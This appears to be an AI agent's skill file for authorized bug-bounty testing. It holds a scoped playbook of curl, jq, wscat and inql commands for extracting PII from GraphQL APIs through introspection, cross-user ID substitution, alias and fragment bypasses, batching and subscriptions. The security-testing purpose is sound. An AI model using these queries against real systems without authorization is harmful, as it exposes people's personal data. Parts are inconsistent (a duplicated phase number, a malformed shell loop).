---
name: graphql-pii
description: "Invoke this skill when the target exposes a GraphQL API and the task is finding PII exposure vulnerabilities: schema introspection to map PII fields (email, phone, ID card, passport, address, DOB), nested object traversal to reach other users' sensitive data, batching attacks to bypass per-query rate limits, alias technique for field-restriction bypass, unauthenticated GraphiQL playground exploitation, and subscription endpoints that stream PII events. Bug bounty and authorized engagement use only."
---

# GraphQL PII Extraction

Under an **authorized** engagement, exploit GraphQL API misconfigurations to find PII exposure vulnerabilities. GraphQL's flexible query language and common authorization gaps make it a high-value target: introspection reveals the full data model including sensitive types, nested traversal can reach other users' objects across relationship edges, and batching bypasses rate limits on sensitive lookups. Prove each finding with one confirming record from your own test accounts — never bulk-enumerate real user data.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Running introspection to discover schema types and PII fields | Extracting or storing real users' PII beyond the minimum confirming record |
| Cross-account test: account A fetching account B's PII node with B's known ID | Enumerating real users via paginated/batched queries to build a dataset |
| Testing unauthenticated GraphiQL playground with your own test account data | Running compute-exhaustion alias/depth attacks beyond minimal proof |
| Collecting one confirming response proving another user's PII is accessible | Downloading bulk user records, contacts lists, or document collections |

## Phase 1: GraphQL endpoint discovery

```bash
# Common GraphQL endpoint paths — test each
for path in /graphql /api/graphql /v1/graphql /query /gql /api/query /graphql/v1 /graphql/api /data; do
  status=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://target.example.com${path}" \
    -H "Content-Type: application/json" -d '{"query":"{ __typename }"}')
  echo "$path → $status"
done

# Check for GraphiQL playground (unauthenticated access = critical)
curl -sI "https://target.example.com/graphql" -H "Accept: text/html" | grep -i "content-type"
# text/html with GraphiQL = playground exposed

# Subscription endpoints (WebSocket)
# ws://target.example.com/graphql
# Check JS bundles for ws:// or wss:// + graphql
```

## Phase 2: Schema introspection and PII field mapping

```bash
# Full introspection — dumps entire schema
curl -s "https://api.target.example.com/graphql" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=<your-session>" \
  -d '{
    "query": "{ __schema { types { name kind fields { name type { name kind ofType { name kind } } } } } }"
  }' | jq . > schema_full.json

# Extract all PII-related field names across all types
jq -r '.data.__schema.types[].fields[]? | select(.name | test("email|phone|mobile|address|dob|birth|ssn|national|passport|id_card|license|kyc|identity|personal|contact|avatar|photo|document|verification|zip|postal|gender|race|ethnicity|religion|income|salary|bank|card|account_number")) | "\(.name)"' schema_full.json | sort -u

# Find types that hold user PII
jq -r '.data.__schema.types[] | select(.name | test("User|Profile|Account|Person|Customer|Member|Identity|KYC|Document|Contact")) | .name' schema_full.json
```

**If introspection is blocked, try field suggestion:**

```bash
# GraphQL often suggests valid field names on typos — use to discover hidden fields
curl -s "https://api.target.example.com/graphql" \
  -H "Content-Type: application/json" \
  -H "Cookie: session=<your-session>" \
  -d '{"query": "{ user { email_address phone_number national_id passport_number } }"}' \
  | jq '.errors[].message'
# "Did you mean email? phone? nationalId?" → reveals real field names
```

## Phase 3: Cross-user PII access via nested traversal

The core GraphQL IDOR attack — traverse relationship edges to reach another user's PII node:

```bash
# Step 1: map your own account's object graph
curl -s "https://api.target.example.com/graphql" \
  -H "Cookie: session=<your-session>" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ me { id email phone address { street city zip } documents { id type url } } }"}' | jq .

# Step 2: substitute another user's ID directly in a query
# (account B's user ID obtained from public profile, comment, or previous response)
curl -s "https://api.target.example.com/graphql" \
  -H "Cookie: session=<A_session>" \
  -H "Content-Type: application/json" \
  -d "{\"query\": \"{ user(id: \\\"<B_user_id>\\\") { email phone address { street city } documents { id type url } } }\"}" | jq .
# If B's email/phone/address returned with A's session → GraphQL IDOR (Critical)

# Step 3: traverse via relationships to reach PII of users you are connected to
# e.g. orders → buyer PII, messages → recipient PII, comments → author PII
curl -s "https://api.target.example.com/graphql" \
  -H "Cookie: session=<your-session>" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ orders { id buyer { email phone address { street city } } } }"}' | jq .
```

## Phase 4: Alias technique for field-restriction bypass

Some implementations block direct field access but allow aliases:

```bash
# Try aliasing sensitive fields with different names
curl -s "https://api.target.example.com/graphql" \
  -H "Cookie: session=<your-session>" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "{ me { e: email p: phone n: nationalId a: address { s: street c: city z: zip } } }"
  }' | jq .

# Fragment-based bypass
curl -s "https://api.target.example.com/graphql" \
  -H "Cookie: session=<your-session>" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "fragment PII on User { email phone nationalId address { street city } } { me { ...PII } }"
  }' | jq .
```

## Phase 5: Batching to bypass rate limits on PII lookups

```bash
# Batch query: look up multiple users in one request (bypasses per-request rate limit)
# Use ONLY your own two test account IDs — not real user IDs
curl -s "https://api.target.example.com/graphql" \
  -H "Cookie: session=<your-session>" \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "{ user(id: \"<A_id>\") { email phone } }"},
    {"query": "{ user(id: \"<B_id>\") { email phone } }"}
  ]' | jq .
# If both return PII → batching bypasses per-operation auth check

# Alias-based batching (all in one request)
curl -s "https://api.target.example.com/graphql" \
  -H "Cookie: session=<your-session>" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "{ u1: user(id: \"<A_id>\") { email phone } u2: user(id: \"<B_id>\") { email phone } }"
  }' | jq .
```

## Phase 6: Unauthenticated GraphiQL playground

```bash
# If GraphiQL is accessible without authentication:
# 1. Open https://target.example.com/graphql in browser (GET request)
# 2. Run introspection from the playground UI
# 3. Test: can you query user data without a session?

curl -s "https://api.target.example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ users { email phone address { city } } }"}' | jq .
# No auth cookie → 200 with PII = Critical unauthenticated PII exposure

# Check for debug/trace mode returning query metadata
curl -s "https://api.target.example.com/graphql?debug=1" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ me { id } }"}' | jq '.extensions'
```

## Phase 7: Subscription PII streaming

```bash
# WebSocket subscriptions may stream PII events for all users
# Use wscat or websocat to test
wscat -c "wss://api.target.example.com/graphql" \
  --header "Cookie: session=<your-session>"
# Send subscription:
# {"type":"start","id":"1","payload":{"query":"subscription { userUpdated { email phone address { city } } }"}}
# If you receive updates for users other than yourself → real-time PII stream
```

## Phase 7: inql — automated GraphQL schema dump and PII field enumeration

```bash
SESSION="<your-session-cookie>"
TARGET="https://target.example.com/graphql"

# inql generates a full schema dump and finds potential attack paths
inql -t "$TARGET" \
    --header "Cookie: session=${SESSION}" \
    -o /tmp/inql_output/ 2>/dev/null

echo "=== inql output ==="
ls /tmp/inql_output/

# inql generates .graphql schema and attack queries
# Check the schema dump for PII field names
cat /tmp/inql_output/*.graphql 2>/dev/null | grep -iE \
    "phone|email|mobile|address|id_card|national|passport|dob|birth|gender|name|ssn" | head -30

# inql also generates pre-built queries for each type
# Run the user/account/profile queries automatically
ls /tmp/inql_output/query/ 2>/dev/null | grep -iE "user|account|profile|customer|member"

# Try the auto-generated PII queries
for query_file in /tmp/inql_output/query/*user* /tmp/inql_output/query/*account* /tmp/inql_output/query/*profile* 2>/dev/null; do
    [ -f "$query_file" ] || continue
    echo "=== Running: $(basename $query_file) ==="
    curl -s -X POST "$TARGET" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "{\"query\": \"$(cat $query_file | tr -d '\n' | sed 's/"/\\"/g')\"}" | jq . | head -20
done
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl + jq | Introspection, field testing, cross-account queries | Always available |
| inql | Automated GraphQL schema dump, PII field enumeration, attack query generation | Available after rebuild |
| graphql-cop | GraphQL security audit (introspection, batching, DoS) | Available in image |
| wscat | WebSocket subscription testing | Available in image |
| ffuf | GraphQL endpoint path brute force | Available in image |

## Completion self-check

- [ ] All common GraphQL endpoint paths were tested; playground exposure was checked.
- [ ] Full schema introspection was run; all PII-related types and fields were mapped.
- [ ] Cross-user PII access was tested by substituting another user's ID (two test accounts).
- [ ] Nested traversal via relationship edges was tested for reaching connected users' PII.
- [ ] Alias and fragment techniques were tested if direct field access was blocked.
- [ ] Batching was tested to verify per-operation rate limiting and auth checks apply to batched queries.
- [ ] Subscriptions were tested if the endpoint supports WebSocket upgrades.
- [ ] Proof uses one confirming record from test accounts; no real user PII was collected.
